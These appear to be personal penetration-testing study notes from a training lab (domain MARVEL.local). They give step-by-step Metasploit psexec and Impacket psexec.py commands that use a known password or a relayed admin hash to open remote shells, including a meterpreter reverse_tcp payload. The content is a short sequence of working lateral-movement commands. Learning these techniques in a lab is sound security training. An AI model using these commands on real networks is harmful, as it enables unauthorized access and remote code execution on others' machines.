### using metasploit (do this when we know user password or hash)
- msfconsole
- search psexec
- use exploit/windows/smb/psexec
- set payload windows/x64/meterpreter/reverse_tcp
- set RHOSTS dcpc1ip(punisherip)
- set smbdomain MARVEL.local
- set smbuser fcastle
- set smbpass Password1
- show targets
- run
- shell opened
- background
- options
- set smbuser administrator
- unset smbdomain
- use hash from previous smb relay attack
- set smbpass adminhash
- run
- shell spawned


### using psexec tool from pimpmykali (manual way)
- psexec.py MARVEL/fcastle:'Password1'@punisherip
- shell spawned
- psexec.py administrator@ip -hashes adminhash
- shell spawned

- If psexec doesnot work use wmiexec or smbexec same command rest


## Initial Internal Attack Strategy

![[Pasted image 20250421081706.png]]